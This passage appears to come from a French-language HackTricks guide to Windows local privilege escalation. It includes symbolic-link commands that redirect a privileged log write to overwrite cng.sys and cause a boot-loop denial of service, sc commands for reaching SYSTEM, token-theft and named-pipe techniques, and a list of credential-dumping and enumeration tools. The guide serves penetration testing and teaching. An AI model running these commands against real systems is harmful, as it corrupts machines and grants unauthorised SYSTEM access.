- Si vous le **créez au préalable sous forme de dossier**, Windows ne parvient pas à charger le véritable pilote au démarrage.
- Ensuite, Windows tente de charger `cng.sys` au démarrage.
- Il voit le dossier, **ne parvient pas à trouver le véritable pilote** et **plante ou bloque le démarrage**.
- Il n’y a **aucune solution de repli** ni **aucune récupération** sans intervention externe (p. ex., réparation du démarrage ou accès au disque).

### <span class="translation-source-anchor" id="from-privileged-logbackup-paths--om-symlinks-to-arbitrary-file-overwrite--boot-dos"></span>Des chemins de journaux/sauvegardes privilégiés et des liens symboliques OM à l’écrasement arbitraire de fichiers / au déni de service au démarrage

Lorsqu’un **service privilégié** écrit des journaux/exportations vers un chemin lu dans une **configuration modifiable**, redirigez ce chemin à l’aide de **liens symboliques du Gestionnaire d’objets + points de montage NTFS** pour transformer l’écriture privilégiée en écrasement arbitraire (même **sans** SeCreateSymbolicLinkPrivilege).<sup>[[15]](#references)</sup>

**Conditions requises**
- Le fichier de configuration qui stocke le chemin de destination est accessible en écriture à l’attaquant (p. ex. `%ProgramData%\...\.ini`).
- Possibilité de créer un point de montage vers `\RPC Control` et un lien symbolique de fichier OM (les [outils de test de liens symboliques](https://github.com/googleprojectzero/symboliclink-testing-tools) de James Forshaw).<sup>[[16]](#references)[[17]](#references)</sup>
- Une opération privilégiée qui écrit dans ce chemin (journal, exportation, rapport).

**Exemple de chaîne d’exploitation**
1. Lire le fichier de configuration pour retrouver la destination du journal privilégié, p. ex. `SMSLogFile=C:\users\iconics_user\AppData\Local\Temp\logs\log.txt` dans `C:\ProgramData\ICONICS\IcoSetup64.ini`.
2. Rediriger le chemin sans droits d’administrateur :
```cmd
mkdir C:\users\iconics_user\AppData\Local\Temp\logs
CreateMountPoint C:\users\iconics_user\AppData\Local\Temp\logs \RPC Control
CreateSymlink "\\RPC Control\\log.txt" "\\??\\C:\\Windows\\System32\\cng.sys"
```
3. Attendre que le composant privilégié écrive le journal (p. ex. un administrateur déclenche « envoyer un SMS de test »). L’écriture aboutit alors dans `C:\Windows\System32\cng.sys`.
4. Inspecter la cible écrasée (analyseur hexadécimal/PE) pour confirmer la corruption ; le redémarrage force Windows à charger le pilote à l’emplacement altéré → **boucle de démarrage provoquant un déni de service**. Cette technique s’applique également à tout fichier protégé qu’un service privilégié ouvrira en écriture.

> `cng.sys` est normalement chargé depuis `C:\Windows\System32\drivers\cng.sys`, mais si une copie existe dans `C:\Windows\System32\cng.sys`, celle-ci peut être essayée en premier, ce qui en fait une cible fiable pour provoquer un déni de service avec des données corrompues.



## <span class="translation-source-anchor" id="from-high-integrity-to-system"></span>**Du niveau d’intégrité élevé au niveau SYSTEM**

### <span class="translation-source-anchor" id="new-service"></span>**Nouveau service**

Si vous exécutez déjà un processus avec un niveau d’intégrité élevé, le **passage au niveau SYSTEM** peut être simple : il suffit de **créer et d’exécuter un nouveau service** :

```
sc create newservicename binPath= "C:\windows\system32\notepad.exe"
sc start newservicename
```

> [!TIP]
> Lors de la création du binaire du service, assurez-vous qu’il s’agit d’un service valide ou que le binaire effectue rapidement les actions nécessaires, car il sera arrêté au bout de 20 s s’il ne s’agit pas d’un service valide.

### AlwaysInstallElevated

À partir d’un processus avec un niveau d’intégrité élevé, vous pouvez essayer **d’activer les entrées de registre AlwaysInstallElevated** et **d’installer** un shell inversé à l’aide d’un wrapper _**.msi**_ .\
[Vous trouverez ici plus d’informations sur les clés de registre concernées et sur l’installation d’un package _.msi_ .](#alwaysinstallelevated)

### <span class="translation-source-anchor" id="high--seimpersonate-privilege-to-system"></span>Du niveau d’intégrité élevé et du privilège SeImpersonate au niveau SYSTEM

**Vous pouvez** [**trouver le code ici**](seimpersonate-from-high-to-system.md).

### <span class="translation-source-anchor" id="from-sedebug--seimpersonate-to-full-token-privileges"></span>Des privilèges SeDebug + SeImpersonate aux privilèges de jeton complets

Si vous disposez de ces privilèges de jeton (vous les trouverez probablement dans un processus ayant déjà un niveau d’intégrité élevé), vous pourrez **ouvrir presque n’importe quel processus** (à l’exception des processus protégés) grâce au privilège SeDebug, **copier le jeton** du processus et créer un **processus arbitraire avec ce jeton**.\
Avec cette technique, on **sélectionne généralement n’importe quel processus exécuté en tant que SYSTEM disposant de tous les privilèges du jeton** (_oui, il existe des processus SYSTEM qui ne disposent pas de tous les privilèges du jeton_).\
**Vous trouverez un** [**exemple de code mettant en œuvre la technique proposée ici**](sedebug-+-seimpersonate-copy-token.md).

### <span class="translation-source-anchor" id="named-pipes"></span>**Pipes nommés**

Cette technique est utilisée par Meterpreter pour élever les privilèges dans `getsystem`. La technique consiste à **créer un tube, puis à créer ou détourner un service pour écrire dans ce tube**. Ensuite, le **serveur** qui a créé le tube à l’aide du privilège **`SeImpersonate`** pourra **usurper le jeton** du client du tube (le service) et obtenir ainsi les privilèges SYSTEM.\
Si vous voulez [**en savoir plus sur les tubes nommés, vous devriez lire ceci**](#named-pipe-client-impersonation).\
Si vous voulez lire un exemple expliquant [**comment passer d’une intégrité élevée à System à l’aide de tubes nommés, vous devriez lire ceci**](from-high-integrity-to-system-with-name-pipes.md).

### <span class="translation-source-anchor" id="dll-hijacking"></span>Détournement de DLL

Si vous parvenez à **détourner une DLL** **chargée** par un **processus** exécuté en tant que **SYSTEM** , vous pourrez exécuter du code arbitraire avec ces autorisations. Le détournement de DLL est donc également utile pour ce type d’élévation de privilèges. De plus, il est **beaucoup plus facile à réaliser à partir d’un processus d’intégrité élevée** , car celui-ci dispose d’**autorisations d’écriture** sur les dossiers utilisés pour charger les DLL.\
**Vous pouvez** [**en apprendre davantage sur le détournement de DLL ici**](dll-hijacking/index.html).

### <span class="translation-source-anchor" id="from-administrator-or-network-service-to-system"></span>**Du compte Administrateur ou Network Service à System**

- [https://github.com/sailay1996/RpcSsImpersonator](https://github.com/sailay1996/RpcSsImpersonator)
- [https://decoder.cloud/2020/05/04/from-network-service-to-system/](https://decoder.cloud/2020/05/04/from-network-service-to-system/)
- [https://github.com/decoder-it/NetworkServiceExploit](https://github.com/decoder-it/NetworkServiceExploit)

### <span class="translation-source-anchor" id="from-local-service-or-network-service-to-full-privs"></span>Du compte LOCAL SERVICE ou NETWORK SERVICE aux privilèges complets

**À lire :** [**https://github.com/itm4n/FullPowers**](https://github.com/itm4n/FullPowers)

## <span class="translation-source-anchor" id="more-help"></span>Aide supplémentaire

[Binaires statiques d’Impacket](https://github.com/ropnop/impacket_static_binaries)

## <span class="translation-source-anchor" id="useful-tools"></span>Outils utiles

**Meilleur outil pour rechercher des vecteurs d’élévation de privilèges locaux sous Windows :** [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)

**PS**

[**PrivescCheck**](https://github.com/itm4n/PrivescCheck)\
[**PowerSploit-Privesc(PowerUP)**](https://github.com/PowerShellMafia/PowerSploit) **-- Recherche les mauvaises configurations et les fichiers sensibles (**[**voir ici**](https://github.com/carlospolop/hacktricks/blob/master/windows/windows-local-privilege-escalation/broken-reference/README.md)**). Détecté.**\
[**JAWS**](https://github.com/411Hall/JAWS) **-- Vérifiez certaines erreurs de configuration possibles et recueillez des informations (**[**consultez cette page**](https://github.com/carlospolop/hacktricks/blob/master/windows/windows-local-privilege-escalation/broken-reference/README.md)).\
[**privesc** ](https://github.com/enjoiz/Privesc)**-- Recherche les mauvaises configurations**\
[**SessionGopher**](https://github.com/Arvanaghi/SessionGopher) **-- Extrait les informations des sessions enregistrées de PuTTY, WinSCP, SuperPuTTY, FileZilla et RDP. Utilisez -Thorough en local.**\
[**Invoke-WCMDump**](https://github.com/peewpw/Invoke-WCMDump) **-- Extrait les identifiants du Gestionnaire d’informations d’identification. Détecté.**\
[**DomainPasswordSpray**](https://github.com/dafthack/DomainPasswordSpray) **-- Tester les mots de passe collectés sur le domaine**\
[**Inveigh**](https://github.com/Kevin-Robertson/Inveigh) **-- Inveigh est un outil PowerShell d’usurpation ADIDNS/LLMNR/mDNS et d’interception de type « homme du milieu ».**\
[**WindowsEnum**](https://github.com/absolomb/WindowsEnum/blob/master/WindowsEnum.ps1) **-- Énumération de base des possibilités d’élévation de privilèges sous Windows**\
[~~**Sherlock**~~](https://github.com/rasta-mouse/Sherlock) **~~**~~ -- Rechercher les vulnérabilités connues permettant une élévation de privilèges (OBSOLETÉ au profit de Watson)\
[~~**WINspect**~~](https://github.com/A-mIn3/WINspect) -- Vérifications locales **(droits d’administrateur requis)**

**Exécutable**

[**Watson**](https://github.com/rasta-mouse/Watson) -- Recherche les vulnérabilités connues permettant une élévation de privilèges (doit être compilé avec VisualStudio) ([**précompilé**](https://github.com/carlospolop/winPE/tree/master/binaries/watson))\
[**SeatBelt**](https://github.com/GhostPack/Seatbelt) -- Parcourt l’hôte à la recherche de mauvaises configurations (plutôt un outil de collecte d’informations qu’un outil d’élévation de privilèges) (doit être compilé) ([**précompilé**](https://github.com/carlospolop/winPE/tree/master/binaries/seatbelt))\
[**LaZagne**](https://github.com/AlessandroZ/LaZagne) **-- Extrait les identifiants de nombreux logiciels (exécutable précompilé sur GitHub)**\
[**SharpUP**](https://github.com/GhostPack/SharpUp) **-- Portage de PowerUp en C#**\
[~~**Beroot**~~](https://github.com/AlessandroZ/BeRoot) **~~**~~ -- Recherche les mauvaises configurations (exécutable précompilé sur GitHub). Déconseillé. Il fonctionne mal sous Win10.\
[~~**Windows-Privesc-Check**~~](https://github.com/pentestmonkey/windows-privesc-check) -- Recherche les mauvaises configurations éventuelles (exécutable généré avec Python). Déconseillé. Il fonctionne mal sous Win10.

**Lot**

[**winPEASbat** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)-- Outil créé à partir de cet article (il n’a pas besoin d’accesschk pour fonctionner correctement, mais peut l’utiliser).

**Local**

[**Windows-Exploit-Suggester**](https://github.com/GDSSecurity/Windows-Exploit-Suggester) -- Lit la sortie de **systeminfo** et recommande des exploits fonctionnels (Python local)\
[**Windows Exploit Suggester Next Generation**](https://github.com/bitsadmin/wesng) -- Lit la sortie de **systeminfo** et recommande des exploits fonctionnels (Python local)

**Meterpreter**

_multi/recon/local_exploit_suggestor_

Vous devez compiler le projet avec la bonne version de .NET ([voir ici](https://rastamouse.me/2018/09/a-lesson-in-.net-framework-versions/)). Pour connaître la version de .NET installée sur la machine cible, vous pouvez exécuter :

```
C:\Windows\microsoft.net\framework\v4.0.30319\MSBuild.exe -version #Compile the code with the version given in "Build Engine version" line
```





## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Principes fondamentaux de l’élévation de privilèges sous Windows](http://www.fuzzysecurity.com/tutorials/16.html)
- [2] [Élever ses privilèges en exploitant des permissions de dossier trop faibles](http://www.greyhathacker.net/?p=738)
- [3] [Élévation de privilèges sous Windows — aide-mémoire](http://it-ovid.blogspot.com/2012/02/windows-privilege-escalation.html)
- [4] [lpeworkshop - Atelier d’escalade de privilèges local sous Windows / Linux](https://github.com/sagishahar/lpeworkshop)
- [5] [DerbyCon 3.0 - Attaques Windows : AT est le nouveau noir (Rob Fuller et Chris Gates)](https://www.youtube.com/watch?v=_8xJaaQlpBo)
- [6] [Escalade de privilèges - Windows - Guide complet OSCP](https://sushant747.gitbooks.io/total-oscp-guide/privilege_escalation_windows.html)
- [7] [Windows - Escalade de privilèges - PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Windows%20-%20Privilege%20Escalation.md)
- [8] [Guide d’escalade de privilèges Windows](https://www.absolomb.com/2018-01-26-Windows-Privilege-Escalation-Guide/)
- [9] [Liste de contrôle pour l’escalade de privilèges Windows](https://github.com/netbiosX/Checklists/blob/master/Windows-Privilege-Escalation.md)
- [10] [Escalade de privilèges Windows](https://github.com/frizb/Windows-Privilege-Escalation)
- [11] [Méthodes d’escalade de privilèges Windows pour les pentesters](https://pentest.blog/windows-privilege-escalation-methods-for-pentesters/)
- [12] [0xdf – HTB/VulnLab JobTwo : hameçonnage par macro VBA Word via SMTP → déchiffrement des identifiants hMailServer → Veeam CVE-2023-27532 vers SYSTEM](https://0xdf.gitlab.io/2026/01/27/htb-jobtwo.html)
- [13] [HTB Reaper : fuite par chaîne de format + dépassement de tampon sur la pile → ROP VirtualAlloc (RCE) et vol de jeton du noyau](https://0xdf.gitlab.io/2025/08/26/htb-reaper.html)
- [14] [Check Point Research – À la poursuite du renard argenté : jeu du chat et de la souris dans les ombres du noyau](https://research.checkpoint.com/2025/silver-fox-apt-vulnerable-drivers/)
- [15] [Unit 42 – Vulnérabilité du système de fichiers privilégié présente dans un système SCADA](https://unit42.paloaltonetworks.com/iconics-suite-cve-2025-0921/)
- [16] [Outils de test des liens symboliques – utilisation de CreateSymlink](https://github.com/googleprojectzero/symboliclink-testing-tools/blob/main/CreateSymlink/CreateSymlink_readme.txt)
- [17] [Retour vers le passé : exploiter les liens symboliques sous Windows](https://infocon.org/cons/SyScan/SyScan%202015%20Singapore/SyScan%202015%20Singapore%20presentations/SyScan15%20James%20Forshaw%20-%20A%20Link%20to%20the%20Past.pdf)
- [18] [Adieu à RegPwn – MDSec](https://www.mdsec.co.uk/2026/03/rip-regpwn/)
- [19] [BOF RegPwn (portage BOF de Cobalt Strike)](https://github.com/Flangvik/RegPwnBOF)
- [20] [ZDI - Node.js : les pièges de confiance, résolution dangereuse des modules sous Windows](https://www.thezdi.com/blog/2026/4/8/nodejs-trust-falls-dangerous-module-resolution-on-windows)
- [21] [Modules Node.js : chargement depuis les dossiers `node_modules`](https://nodejs.org/api/modules.html#loading-from-node_modules-folders)
- [22] [npm package.json: `optionalDependencies`](https://docs.npmjs.com/cli/v11/configuring-npm/package-json#optionaldependencies)
- [23] [Moniteur de processus (Procmon)](https://learn.microsoft.com/en-us/sysinternals/downloads/procmon)
- [24] [Trail of Bits - Défis de la liste de contrôle C/C++, résolus](https://blog.trailofbits.com/2026/05/05/c/c-checklist-challenges-solved/)
- [25] [Microsoft Learn - Fonction RtlQueryRegistryValues](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-rtlqueryregistryvalues)
- [26] [Galerie PowerShell - NtObjectManager](https://www.powershellgallery.com/packages/NtObjectManager/2.0.1)
- [27] [zone de sécurité - CVE-2026-36213](https://github.com/sec-zone/CVE-2026-36213)
- [28] [sec-zone - Détournement des binaires de service](https://github.com/sec-zone/Hijack-service-binaries)
- [29] [Pwn2Own avec Microslop : chaîner CLDFLT et les conditions de concurrence du noyau DirectX pour une élévation de privilèges locale sous Windows](https://dungnm.hashnode.dev/pwn2own-with-microslop)
- [30] [Un seul anneau d’E/S pour les gouverner tous : une primitive d’exploitation complète en lecture/écriture sous Windows 11](https://windows-internals.com/one-i-o-ring-to-rule-them-all-a-full-read-write-exploit-primitive-on-windows-11/)
- [31] [Exploiter la suppression arbitraire de fichiers pour élever ses privilèges et autres astuces géniales](https://www.zerodayinitiative.com/blog/2022/3/16/abusing-arbitrary-file-deletes-to-escalate-privilege-and-other-great-tricks)
- [32] [thezdi/PoC - Code d’exploitation FilesystemEoPs](https://github.com/thezdi/PoC/tree/main/FilesystemEoPs)
- [33] [GoSecure – Attaques contre WSUS, partie 2 : CVE-2020-1013, une élévation de privilèges locale en un jour sous Windows 10](https://www.gosecure.net/blog/2020/09/08/wsus-attacks-part-2-cve-2020-1013-a-windows-10-local-privilege-escalation-1-day/)
- [34] [Windows 7 : exploration du Gestionnaire d’informations d’identification et du Coffre Windows](https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault)
- [35] [jas502n - PoC CVE-2019-1388](https://github.com/jas502n/CVE-2019-1388)
- [36] [research.nccgroup.com - Délégation Kerberos contrainte basée sur les ressources : quand une modification d’image entraîne une élévation de privilèges](https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation)
- [37] [blog.ropnop.com - Extraction des clés privées SSH de l’agent SSH de Windows 10](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent)
- [38] [SpecterOps – Transformer les serveurs de mise à jour d’entreprise en usines à portes dérobées (0_o) – Partie 1](https://specterops.io/blog/2026/08/05/turning-enterprise-update-servers-into-backdoor-factories-part-1/)
- [39] [SpecterOps – Transformer les serveurs de mise à jour d’entreprise en usines à portes dérobées (0_o) – Partie 2](https://specterops.io/blog/2026/08/05/turning-enterprise-update-servers-into-backdoor-factories-part-2/)
- [40] [bagelByt3s – NotWSUSPicious](https://github.com/bagelByt3s/NotWSUSPicious)
- [41] [Exodus Intelligence - Élévation de privilèges par suppression du dossier Windows Installer de Microsoft](https://blog.exodusintel.com/2026/07/06/microsoft-windows-installer-folder-delete-privilege-escalation/)
- [42] [Centre de réponse de sécurité Microsoft - CVE-2025-27727](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-27727)
- [43] [MDSec - Rappel total : remonter le fil jusqu’à NT AUTHORITY\SYSTEM](https://www.mdsec.co.uk/2026/02/total-recall-retracing-your-steps-back-to-nt-authoritysystem/)
- [44] [NCC Group - avis de faille d’élévation de privilèges liée aux décalages de mémoire partagée de Windows MIDI Services](https://nccgroup.com/research/technical-advisory-microsoft-windows-midi-service-module-escalation-of-privileges-cve-2026-62688)
- [45] [HTB : Eloquia - remplacement d’un exécutable de service .NET verrouillé](https://0xdf.gitlab.io/2026/10/17/htb-eloquia.html)
{{#include ../../banners/hacktricks-training.md}}
